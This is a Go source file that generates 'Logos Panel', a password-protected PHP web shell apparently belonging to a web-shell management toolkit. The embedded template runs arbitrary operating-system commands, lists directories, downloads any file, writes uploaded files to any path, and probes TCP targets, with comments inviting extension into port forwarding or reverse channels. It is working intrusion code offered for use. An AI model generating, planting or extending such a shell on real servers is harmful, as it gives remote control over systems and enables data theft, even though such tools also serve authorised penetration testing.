package generator

import (
	"fmt"
	"strings"
)

// generateFull renders the panel-style tunnel.php skeleton (session login plus
// cmd/ls/get/put/tunnel actions). It is intentionally not protocol-compatible
// with payload.Client.
func generateFull(password string, comments bool) (string, error) {
	header := ""
	if comments {
		hx, err := randomHex(3)
		if err != nil {
			return "", fmt.Errorf("生成随机注释失败: %w", err)
		}
		header = "/* Logos Panel (tunnel.php) · " + hx + " */\n"
	}
	code := strings.ReplaceAll(fullTemplate, "__LOGOS_HEADER__\n", header)
	code = strings.ReplaceAll(code, "__LOGOS_PASSWORD__", phpSingleQuote(password))
	return code, nil
}

// fullTemplate is the session-authenticated panel skeleton. It targets PHP 7.3
// and only uses core functions (session, proc_open, filesystem, streams).
const fullTemplate = `<?php
__LOGOS_HEADER__
session_start();
$__pw = '__LOGOS_PASSWORD__';

function logos_h($v) {
    return htmlspecialchars((string)$v, ENT_QUOTES, 'UTF-8');
}

if (isset($_GET['logout'])) {
    $_SESSION = array();
    session_destroy();
    header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
    exit;
}

$__authed = !empty($_SESSION['logos_panel']);
$__login_err = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['password'])) {
    if (hash_equals($__pw, (string)$_POST['password'])) {
        session_regenerate_id(true);
        $_SESSION['logos_panel'] = true;
        $__authed = true;
    } else {
        $__login_err = '密码错误';
    }
}

if (!$__authed) {
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Logos Panel</title>
<style>body{font-family:system-ui,-apple-system,"Segoe UI",sans-serif;background:#0f172a;color:#e2e8f0;display:flex;min-height:100vh;align-items:center;justify-content:center;margin:0}.box{background:#1e293b;padding:28px 32px;border-radius:10px;width:300px;box-shadow:0 12px 32px rgba(0,0,0,.35)}h1{font-size:18px;margin:0 0 18px}input[type=password]{width:100%;box-sizing:border-box;padding:9px 10px;border-radius:6px;border:1px solid #334155;background:#0f172a;color:#e2e8f0;margin-bottom:12px}button{width:100%;padding:9px;border:0;border-radius:6px;background:#3b82f6;color:#fff;font-weight:600;cursor:pointer}.err{color:#f87171;font-size:13px;margin-bottom:10px}</style>
</head>
<body>
<form class="box" method="post" action="">
<h1>Logos Panel</h1>
<?php if ($__login_err !== '') { echo '<div class="err">' . logos_h($__login_err) . '</div>'; } ?>
<input type="password" name="password" placeholder="密码" autofocus>
<button type="submit">登录</button>
</form>
</body>
</html>
<?php
    exit;
}

$__action = isset($_REQUEST['action']) ? (string)$_REQUEST['action'] : '';

if ($__action === 'cmd') {
    header('Content-Type: text/plain; charset=utf-8');
    $__cmd = isset($_REQUEST['cmd']) ? (string)$_REQUEST['cmd'] : '';
    if ($__cmd === '') {
        echo '命令为空';
        exit;
    }
    $__out = '';
    if (function_exists('proc_open')) {
        $__spec = array(0 => array('pipe', 'r'), 1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
        $__proc = @proc_open($__cmd, $__spec, $__pipes);
        if (is_resource($__proc)) {
            if (isset($__pipes[0]) && is_resource($__pipes[0])) {
                fclose($__pipes[0]);
            }
            $__stdout = (string)stream_get_contents($__pipes[1]);
            fclose($__pipes[1]);
            $__stderr = (string)stream_get_contents($__pipes[2]);
            fclose($__pipes[2]);
            $__code = (int)proc_close($__proc);
            $__out = $__stdout . ($__stderr !== '' ? "\n" . $__stderr : '') . "\n[exit " . $__code . "]";
        }
    }
    if ($__out === '') {
        $__out = (string)@shell_exec($__cmd . ' 2>&1');
    }
    echo $__out;
    exit;
}

if ($__action === 'ls') {
    header('Content-Type: application/json; charset=utf-8');
    $__path = isset($_REQUEST['path']) && $_REQUEST['path'] !== '' ? (string)$_REQUEST['path'] : getcwd();
    $__ok = is_dir($__path);
    $__entries = array();
    if ($__ok) {
        $__items = @scandir($__path);
        if ($__items !== false) {
            foreach ($__items as $__name) {
                if ($__name === '.' || $__name === '..') {
                    continue;
                }
                $__full = rtrim($__path, '/\\') . DIRECTORY_SEPARATOR . $__name;
                $__isdir = is_dir($__full);
                $__sz = $__isdir ? 0 : @filesize($__full);
                $__mt = @filemtime($__full);
                $__entries[] = array(
                    'name' => $__name,
                    'path' => $__full,
                    'type' => $__isdir ? 'dir' : 'file',
                    'size' => $__sz === false ? 0 : (int)$__sz,
                    'modTime' => $__mt === false ? '' : date('Y-m-d H:i', $__mt),
                );
            }
        }
    }
    echo json_encode(array('ok' => $__ok, 'path' => $__path, 'entries' => $__entries, 'error' => $__ok ? '' : '目录不存在: ' . $__path), JSON_UNESCAPED_UNICODE | JSON_INVALID_UTF8_SUBSTITUTE);
    exit;
}

if ($__action === 'get') {
    $__path = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
    if ($__path === '' || !is_file($__path)) {
        header('Content-Type: application/json; charset=utf-8');
        http_response_code(404);
        echo json_encode(array('ok' => false, 'error' => '文件不存在: ' . $__path), JSON_UNESCAPED_UNICODE | JSON_INVALID_UTF8_SUBSTITUTE);
        exit;
    }
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . basename($__path) . '"');
    header('Content-Length: ' . filesize($__path));
    readfile($__path);
    exit;
}

if ($__action === 'put') {
    header('Content-Type: application/json; charset=utf-8');
    $__path = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
    if ($__path === '') {
        echo json_encode(array('ok' => false, 'error' => '缺少 path 参数'), JSON_UNESCAPED_UNICODE);
        exit;
    }
    $__dir = dirname($__path);
    if ($__dir !== '' && $__dir !== '.' && !is_dir($__dir)) {
        @mkdir($__dir, 0777, true);
    }
    $__written = false;
    if (isset($_FILES['file']) && isset($_FILES['file']['tmp_name']) && is_uploaded_file($_FILES['file']['tmp_name'])) {
        $__written = @move_uploaded_file($_FILES['file']['tmp_name'], $__path);
    } elseif (isset($_POST['content'])) {
        $__data = (string)$_POST['content'];
        if (!empty($_POST['base64'])) {
            $__decoded = base64_decode($__data, true);
            $__data = $__decoded === false ? false : $__decoded;
        }
        if ($__data !== false) {
            $__written = @file_put_contents($__path, $__data) !== false;
        }
    }
    if ($__written) {
        echo json_encode(array('ok' => true, 'path' => $__path), JSON_UNESCAPED_UNICODE | JSON_INVALID_UTF8_SUBSTITUTE);
    } else {
        echo json_encode(array('ok' => false, 'error' => '写入失败: ' . $__path), JSON_UNESCAPED_UNICODE | JSON_INVALID_UTF8_SUBSTITUTE);
    }
    exit;
}

if ($__action === 'tunnel') {
    header('Content-Type: application/json; charset=utf-8');
    $__target = isset($_REQUEST['target']) ? (string)$_REQUEST['target'] : '';
    if ($__target === '') {
        echo json_encode(array('ok' => false, 'error' => '缺少 target 参数（形如 host:port）'), JSON_UNESCAPED_UNICODE);
        exit;
    }
    $__endpoint = $__target;
    if (strpos($__endpoint, '://') === false) {
        $__endpoint = 'tcp://' . $__endpoint;
    }
    $__errno = 0;
    $__errstr = '';
    $__sock = @stream_socket_client($__endpoint, $__errno, $__errstr, 5);
    $__connected = false;
    if (is_resource($__sock)) {
        $__connected = true;
        fclose($__sock);
    }
    echo json_encode(array(
        'ok' => true,
        'target' => $__target,
        'connected' => $__connected,
        'message' => 'tunnel 骨架：已探测目标连通性；端口转发/反向通道请按授权场景在此扩展',
    ), JSON_UNESCAPED_UNICODE);
    exit;
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Logos Panel</title>
<style>body{font-family:system-ui,-apple-system,"Segoe UI",sans-serif;background:#0f172a;color:#e2e8f0;margin:0;padding:24px}header{display:flex;justify-content:space-between;align-items:center;margin-bottom:18px}h1{font-size:18px;margin:0}a{color:#93c5fd;text-decoration:none}.warn{background:#7f1d1d;color:#fecaca;padding:10px 14px;border-radius:8px;margin-bottom:16px;font-size:13px}.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(360px,1fr));gap:14px}.card{background:#1e293b;border-radius:10px;padding:16px;box-shadow:0 8px 24px rgba(0,0,0,.28)}h2{font-size:14px;margin:0 0 10px;color:#cbd5e1}form{display:flex;gap:8px;flex-wrap:wrap}input[type=text],input[type=file]{flex:1;min-width:160px;padding:8px 10px;border-radius:6px;border:1px solid #334155;background:#0f172a;color:#e2e8f0}button{padding:8px 14px;border:0;border-radius:6px;background:#3b82f6;color:#fff;font-weight:600;cursor:pointer}.meta{color:#94a3b8;font-size:12px;margin-top:8px;line-height:1.6}</style>
</head>
<body>
<header>
<h1>Logos Panel</h1>
<a href="?logout=1">退出登录</a>
</header>
<?php if ($__pw === 'change-me') { echo '<div class="warn">当前正在使用默认密码 change-me，请立即修改源码中的 $__pw。</div>'; } ?>
<div class="grid">
<div class="card">
<h2>命令执行（cmd）</h2>
<form method="get" action="">
<input type="hidden" name="action" value="cmd">
<input type="text" name="cmd" placeholder="whoami">
<button type="submit">执行</button>
</form>
</div>
<div class="card">
<h2>目录列表（ls）</h2>
<form method="get" action="">
<input type="hidden" name="action" value="ls">
<input type="text" name="path" placeholder="默认当前目录">
<button type="submit">列出</button>
</form>
</div>
<div class="card">
<h2>文件下载（get）</h2>
<form method="get" action="">
<input type="hidden" name="action" value="get">
<input type="text" name="path" placeholder="/path/to/file">
<button type="submit">下载</button>
</form>
</div>
<div class="card">
<h2>文件上传（put）</h2>
<form method="post" action="?action=put" enctype="multipart/form-data">
<input type="text" name="path" placeholder="/path/to/file">
<input type="file" name="file">
<button type="submit">上传</button>
</form>
</div>
<div class="card">
<h2>隧道探测（tunnel）</h2>
<form method="get" action="">
<input type="hidden" name="action" value="tunnel">
<input type="text" name="target" placeholder="127.0.0.1:22">
<button type="submit">探测</button>
</form>
<div class="meta">tunnel 动作为骨架实现：验证目标 TCP 连通性，转发/反连需按授权场景扩展。</div>
</div>
</div>
<div class="meta">
PHP <?php echo logos_h(PHP_VERSION); ?> · cwd <?php echo logos_h(getcwd()); ?>
</div>
</body>
</html>
`
